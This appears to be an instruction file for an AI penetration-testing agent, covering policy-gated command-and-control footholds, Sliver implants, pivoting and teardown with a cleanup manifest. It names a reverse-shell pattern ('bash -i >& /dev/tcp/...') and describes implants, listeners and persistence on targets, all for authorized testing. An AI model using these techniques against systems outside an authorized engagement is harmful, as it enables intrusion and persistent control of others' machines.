---
name: c2-foothold
description: "Invoke when an authorized engagement needs a temporary command-and-control channel or persistence to complete a foothold (ActionPolicy allow_foothold/allow_lateral_movement=true). Covers Sliver/C2 session hygiene, staging via the operator C2 host/ports from the action policy, tunnel/relay use, and teardown verification through cleanup_manifest — no keys in the sandbox, no listener on public interfaces without policy."
---

# C2 foothold and teardown discipline (authorized, policy-gated)

Ported from Cerberos foothold/teardown guidance (Copyright (C) 2025 Keygraph,
Inc., AGPL-3.0-or-later).

## Before starting

- Check `action_policy` (`action_policy` tool):
  - `allow_foothold` must be true; `allow_lateral_movement` for pivoting.
  - `c2_host` / `c2_ports` are the ONLY endpoints a session listener or
    beacon may use; if empty, use the operator-approved host only.
  - `forbid_delete_operations` still applies.
- Never embed private keys or C2 tokens in the sandbox; pull them from the
  operator's secret store at runtime and never echo them into transcripts.
- Prefer one listener and one implant type per host; keep payloads minimal and
  documented.

## Channel options (in order of preference)

1. **Existing operator tunnel** — if the operator provides an HTTP/SOCKS
   tunnel to the target, route tool traffic through it instead of spawning a
   new C2.
2. **Sliver-style session** — start the listener on the policy-defined
   `c2_host:c2_port` (or use an existing session if one is live). Generate
   one implant for the target OS/arch; record the listener config, implant
   hash and session id.
3. **Reverse shell with a local relay** — plain `bash -i >& /dev/tcp/...`
   style relay on the worker only when no C2 sidecar exists; bind localhost
   relays to `127.0.0.1` and record the port (the teardown verifier probes
   the relay port — default 11601).
4. **Tunnel / pivot** — only with `allow_lateral_movement=true`; keep one
   pivot per routable path.

## Session hygiene

- Log the session id, target host, start time, and all commands run in the
  session; copy important output into facts for the report.
- Do not run destructive commands over the C2 channel unless the finding
  requires it and the policy allows.
- Watch for session loss: re-establish once, then escalate via the
  escalation ladder / planner instead of looping.

## Teardown (mandatory)

1. Close every session you opened (kill implants, stop listeners, kill
   relays on the worker).
2. Remove staged files/implant binaries from the target; remove created
   accounts/keys/cron entries.
3. Record each item with the `cleanup_manifest` tool:
   `{"action":"record","kind":"session|host|account|resource","target":"...","status":"done"}`.
4. Run `{"action":"verify"}` — `ok=true` requires zero live sessions, the
   relay port closed and zero pending cleanup entries. The manifest is
   written to the task deliverables and appears in the report appendix.
5. Hand the customer `cleanup_manifest.json` as proof of exit.
